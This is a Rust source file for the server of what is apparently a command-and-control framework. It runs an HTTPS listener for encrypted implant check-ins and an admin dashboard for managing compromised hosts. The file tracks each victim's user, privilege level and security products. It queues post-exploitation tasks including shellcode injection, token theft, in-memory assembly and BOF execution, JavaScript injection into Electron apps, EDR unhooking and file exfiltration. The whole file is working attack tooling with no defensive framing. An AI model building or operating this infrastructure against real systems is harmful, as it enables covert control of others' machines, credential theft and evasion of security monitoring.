use crate::AppState;
use axum::{
    extract::{Path, State},
    http::StatusCode,
    routing::{get, post},
    Json, Router,
};
use base64::{engine::general_purpose::STANDARD as B64, Engine};
use chrono::Utc;
use serde::{Deserialize, Serialize};
use shared::protocol::{Beacon, BeaconResponse, Task, TaskOp};
use std::sync::Arc;
use tracing::{info, warn};

// ── Dashboard HTML (embedded at compile time) ─────────────────────────────

const DASHBOARD_HTML: &str = include_str!("dashboard.html");

async fn serve_dashboard() -> axum::response::Html<&'static str> {
    axum::response::Html(DASHBOARD_HTML)
}

// ── JSON response structs ─────────────────────────────────────────────────

/// Session summary for the dashboard session list.
#[derive(Serialize)]
struct SessionJson {
    id: String,
    short_id: String,
    hostname: String,
    username: String,
    domain: String,
    os_version: String,
    arch: String,
    internal_ips: Vec<String>,
    process_name: String,
    pid: u32,
    integrity: String,
    av_edr: Vec<String>,
    sleep_interval: u64,
    jitter: f64,
    first_seen: String,
    last_seen_secs: i64,
    pending_tasks: usize,
}

/// Task result for the dashboard output viewer.
#[derive(Serialize)]
struct TaskResultJson {
    task_id: String,
    short_id: String,
    success: bool,
    output: String,
    received_at: String,
}

/// Response after queuing a task.
#[derive(Serialize)]
struct TaskQueuedJson {
    task_id: String,
    short_id: String,
    status: String,
}

/// Request body for queuing a task via the dashboard.
#[derive(Deserialize)]
struct TaskRequest {
    op: String,
    // Optional fields used by specific task types
    path: Option<String>,
    interval_secs: Option<u64>,
    jitter: Option<f64>,
    bof_data: Option<String>,
    args: Option<String>,
    // Electron fields
    exe_path: Option<String>,
    js_payload: Option<String>,
    app_dir: Option<String>,
    // Registry fields
    hive: Option<String>,
    value: Option<String>,
    // Upload fields
    data: Option<String>,
    // Post-exploitation fields
    shellcode: Option<String>,
    pid: Option<u32>,
    target: Option<String>,
    assembly: Option<String>,
    runtime: Option<String>,
    domain: Option<String>,
    user: Option<String>,
    password: Option<String>,
}

// ── Listener startup ──────────────────────────────────────────────────────

/// Start the HTTPS listener.
///
/// The route path comes from the loaded malleable profile so the server
/// accepts check-ins on the same URI the implant was compiled with.
pub async fn start(state: Arc<AppState>, addr: &str) {
    let beacon_uri = state.profile.beacon_uri.clone();

    let app = Router::new()
        // Implant beacon route
        .route(&beacon_uri, post(handle_beacon))
        // Admin JSON API
        .route("/admin/sessions", get(list_sessions))
        .route("/admin/bof/:session_id", post(queue_bof))
        .route("/admin/results/:session_id", get(get_results))
        .route("/admin/task/:session_id", post(queue_task))
        // Dashboard
        .route("/admin/dashboard", get(serve_dashboard))
        .with_state(state.clone());

    let addr: std::net::SocketAddr = addr.parse().expect("valid listen address");

    // TLS: use operator-provided cert/key if available, else self-signed
    let tls_config = if let (Some(cert_path), Some(key_path)) = (&state.tls_cert, &state.tls_key) {
        info!("Loading TLS cert from {cert_path} + {key_path}");
        axum_server::tls_rustls::RustlsConfig::from_pem_file(cert_path, key_path)
            .await
            .expect("TLS config from files")
    } else {
        // Generate self-signed TLS cert
        let cert = rcgen::generate_simple_self_signed(vec!["localhost".into()])
            .expect("cert generation");
        let cert_pem = cert.cert.pem();
        let key_pem = cert.key_pair.serialize_pem();

        axum_server::tls_rustls::RustlsConfig::from_pem(
            cert_pem.into_bytes(),
            key_pem.into_bytes(),
        )
        .await
        .expect("TLS config")
    };

    info!("HTTPS listener on {addr} — beacon path: {beacon_uri}");
    info!("Dashboard: https://{addr}/admin/dashboard");

    axum_server::bind_rustls(addr, tls_config)
        .serve(app.into_make_service())
        .await
        .expect("listener failed");
}

// ── Beacon handler (encrypted, implant traffic) ───────────────────────────

/// Handle an encrypted beacon check-in.
async fn handle_beacon(
    State(state): State<Arc<AppState>>,
    body: axum::body::Bytes,
) -> Result<axum::body::Bytes, StatusCode> {
    // The implant may wrap the base64 payload in a JSON envelope for profiles
    // with a json content type: {"d":"<base64>","v":1}. Detect and unwrap.
    let b64_payload = if body.starts_with(b"{") {
        #[derive(Deserialize)]
        struct Envelope { d: String }
        let env: Envelope = serde_json::from_slice(&body).map_err(|_| {
            warn!("bad JSON envelope from client");
            StatusCode::BAD_REQUEST
        })?;
        env.d.into_bytes()
    } else {
        body.to_vec()
    };

    let encrypted = B64.decode(&b64_payload).map_err(|_| {
        warn!("bad base64 from client");
        StatusCode::BAD_REQUEST
    })?;

    let plaintext = state.crypto.decrypt(&encrypted).map_err(|e| {
        warn!("decrypt failed: {e}");
        StatusCode::BAD_REQUEST
    })?;

    let beacon: Beacon = serde_json::from_slice(&plaintext).map_err(|e| {
        warn!("bad beacon JSON: {e}");
        StatusCode::BAD_REQUEST
    })?;

    let beacon_id = beacon.id.clone();
    let has_info = beacon.info.is_some();
    let result_count = beacon.results.len();

    // Registration token validation on first check-in
    if has_info && !state.reg_tokens.is_empty() {
        let is_known = {
            let sessions = state.sessions.read().await;
            sessions.sessions.contains_key(&beacon_id)
        };

        if !is_known {
            let token_valid = beacon
                .reg_token
                .as_ref()
                .map(|t| state.reg_tokens.contains(t))
                .unwrap_or(false);

            if !token_valid {
                warn!("[!] Rejected implant {} — invalid or missing registration token", &beacon_id[..8]);
                return Err(StatusCode::FORBIDDEN);
            }
        }
    }

    let tasks = {
        let mut sessions = state.sessions.write().await;
        sessions.process_beacon(beacon)
    };

    if has_info {
        info!("[+] New implant registered: {}", &beacon_id[..8]);
    } else if result_count > 0 {
        info!(
            "[<] {} result(s) from {}",
            result_count,
            &beacon_id[..8]
        );
    }

    if !tasks.is_empty() {
        info!("[>] Sending {} task(s) to {}", tasks.len(), &beacon_id[..8]);
    }

    let response = BeaconResponse { tasks };
    let resp_json = serde_json::to_vec(&response).map_err(|_| StatusCode::INTERNAL_SERVER_ERROR)?;

    let encrypted_resp = state
        .crypto
        .encrypt(&resp_json)
        .map_err(|_| StatusCode::INTERNAL_SERVER_ERROR)?;

    let encoded = B64.encode(&encrypted_resp);
    Ok(axum::body::Bytes::from(encoded))
}

// ── Admin endpoints (JSON, localhost) ─────────────────────────────────────

/// GET /admin/sessions — JSON array of all sessions.
async fn list_sessions(
    State(state): State<Arc<AppState>>,
) -> Json<Vec<SessionJson>> {
    let sessions = state.sessions.read().await;
    let now = Utc::now();

    let list: Vec<SessionJson> = sessions.sessions.values().map(|s| {
        let last_seen_secs = now.signed_duration_since(s.last_seen).num_seconds();

        let (hostname, username, domain, os_version, arch, internal_ips, process_name, pid, integrity, av_edr) =
            match &s.info {
                Some(i) => (
                    i.hostname.clone(),
                    i.username.clone(),
                    i.domain.clone(),
                    i.os_version.clone(),
                    i.arch.clone(),
                    i.internal_ips.clone(),
                    i.process_name.clone(),
                    i.pid,
                    i.integrity.clone(),
                    i.av_edr.clone(),
                ),
                None => (
                    "unknown".into(),
                    "unknown".into(),
                    String::new(),
                    String::new(),
                    String::new(),
                    vec![],
                    String::new(),
                    0,
                    "unknown".into(),
                    vec![],
                ),
            };

        SessionJson {
            id: s.id.clone(),
            short_id: s.id[..8].to_string(),
            hostname,
            username,
            domain,
            os_version,
            arch,
            internal_ips,
            process_name,
            pid,
            integrity,
            av_edr,
            sleep_interval: s.sleep_interval,
            jitter: s.jitter,
            first_seen: s.first_seen.format("%Y-%m-%d %H:%M:%S UTC").to_string(),
            last_seen_secs,
            pending_tasks: s.pending_tasks.len(),
        }
    }).collect();

    Json(list)
}

/// GET /admin/results/:session_id — JSON array of task results.
async fn get_results(
    State(state): State<Arc<AppState>>,
    Path(session_id): Path<String>,
) -> Result<Json<Vec<TaskResultJson>>, StatusCode> {
    let sessions = state.sessions.read().await;
    if let Some(session) = sessions.get(&session_id) {
        let results: Vec<TaskResultJson> = session.task_results.iter().map(|tr| {
            TaskResultJson {
                task_id: tr.result.task_id.clone(),
                short_id: if tr.result.task_id.len() >= 8 { tr.result.task_id[..8].to_string() } else { tr.result.task_id.clone() },
                success: tr.result.success,
                output: tr.result.output.clone(),
                received_at: tr.received_at.format("%H:%M:%S").to_string(),
            }
        }).collect();
        Ok(Json(results))
    } else {
        Err(StatusCode::NOT_FOUND)
    }
}

/// POST /admin/bof/:session_id — queue a BOF (raw bytes body, legacy endpoint).
async fn queue_bof(
    State(state): State<Arc<AppState>>,
    Path(session_id): Path<String>,
    body: axum::body::Bytes,
) -> Result<Json<TaskQueuedJson>, StatusCode> {
    // Body is the raw BOF .o file — base64 encode it for the task
    let b64_bof = B64.encode(&body);
    let task = Task::new(TaskOp::RunBof { bof_data: b64_bof, args: String::new() });
    let tid = task.id.clone();

    let mut sessions = state.sessions.write().await;
    if let Some(session) = sessions.get_mut(&session_id) {
        session.queue_task(task);
        Ok(Json(TaskQueuedJson {
            task_id: tid.clone(),
            short_id: tid[..8].to_string(),
            status: "queued".into(),
        }))
    } else {
        Err(StatusCode::NOT_FOUND)
    }
}

/// POST /admin/task/:session_id — queue any task type via JSON.
///
/// The request body is a JSON object with an `op` field naming the TaskOp
/// variant, plus any additional fields required by that variant.
async fn queue_task(
    State(state): State<Arc<AppState>>,
    Path(session_id): Path<String>,
    Json(req): Json<TaskRequest>,
) -> Result<Json<TaskQueuedJson>, StatusCode> {
    let op_name = req.op;
    let task_op = match op_name.as_str() {
        "SitRep" => TaskOp::SitRep,
        "Whoami" => TaskOp::Whoami,
        "ListProcesses" => TaskOp::ListProcesses,
        "ListConnections" => TaskOp::ListConnections,
        "EnvVars" => TaskOp::EnvVars,
        "DomainInfo" => TaskOp::DomainInfo,
        "ElectronScan" => TaskOp::ElectronScan,
        "Exit" => TaskOp::Exit,

        "ListDir" => TaskOp::ListDir {
            path: req.path.unwrap_or_else(|| ".".into()),
        },
        "Download" => TaskOp::Download {
            path: req.path.ok_or(StatusCode::UNPROCESSABLE_ENTITY)?,
        },
        "Upload" => TaskOp::Upload {
            path: req.path.ok_or(StatusCode::UNPROCESSABLE_ENTITY)?,
            data: req.data.ok_or(StatusCode::UNPROCESSABLE_ENTITY)?,
        },
        "Sleep" => TaskOp::Sleep {
            interval_secs: req.interval_secs.unwrap_or(10),
            jitter: req.jitter.unwrap_or(0.2),
        },
        "RunBof" => TaskOp::RunBof {
            bof_data: req.bof_data.ok_or(StatusCode::UNPROCESSABLE_ENTITY)?,
            args: req.args.unwrap_or_default(),
        },
        "RegQuery" => TaskOp::RegQuery {
            hive: req.hive.ok_or(StatusCode::UNPROCESSABLE_ENTITY)?,
            path: req.path.ok_or(StatusCode::UNPROCESSABLE_ENTITY)?,
            value: req.value,
        },
        "ElectronExec" => TaskOp::ElectronExec {
            exe_path: req.exe_path.ok_or(StatusCode::UNPROCESSABLE_ENTITY)?,
            js_payload: req.js_payload.ok_or(StatusCode::UNPROCESSABLE_ENTITY)?,
        },
        "ElectronInject" => TaskOp::ElectronInject {
            app_dir: req.app_dir.ok_or(StatusCode::UNPROCESSABLE_ENTITY)?,
        },
        "ElectronRemove" => TaskOp::ElectronRemove {
            app_dir: req.app_dir.ok_or(StatusCode::UNPROCESSABLE_ENTITY)?,
        },

        "Shinject" => TaskOp::Shinject {
            shellcode: req.shellcode.ok_or(StatusCode::UNPROCESSABLE_ENTITY)?,
            pid: req.pid.ok_or(StatusCode::UNPROCESSABLE_ENTITY)?,
        },
        "SpawnInject" => TaskOp::SpawnInject {
            shellcode: req.shellcode.ok_or(StatusCode::UNPROCESSABLE_ENTITY)?,
            target: req.target.unwrap_or_default(),
        },
        "ExecuteAssembly" => TaskOp::ExecuteAssembly {
            assembly: req.assembly.ok_or(StatusCode::UNPROCESSABLE_ENTITY)?,
            args: req.args.unwrap_or_default(),
            runtime: req.runtime.unwrap_or_default(),
        },
        "StealToken" => TaskOp::StealToken {
            pid: req.pid.ok_or(StatusCode::UNPROCESSABLE_ENTITY)?,
        },
        "MakeToken" => TaskOp::MakeToken {
            domain: req.domain.ok_or(StatusCode::UNPROCESSABLE_ENTITY)?,
            user: req.user.ok_or(StatusCode::UNPROCESSABLE_ENTITY)?,
            password: req.password.ok_or(StatusCode::UNPROCESSABLE_ENTITY)?,
        },
        "Rev2Self" => TaskOp::Rev2Self,
        "Unhook" => TaskOp::Unhook,

        _ => return Err(StatusCode::UNPROCESSABLE_ENTITY),
    };

    let task = Task::new(task_op);
    let tid = task.id.clone();

    let mut sessions = state.sessions.write().await;
    if let Some(session) = sessions.get_mut(&session_id) {
        session.queue_task(task);
        let id_prefix = if session_id.len() >= 8 { &session_id[..8] } else { &session_id };
        info!("[>] Dashboard queued {} for {}", op_name, id_prefix);
        Ok(Json(TaskQueuedJson {
            task_id: tid.clone(),
            short_id: tid[..8].to_string(),
            status: "queued".into(),
        }))
    } else {
        Err(StatusCode::NOT_FOUND)
    }
}
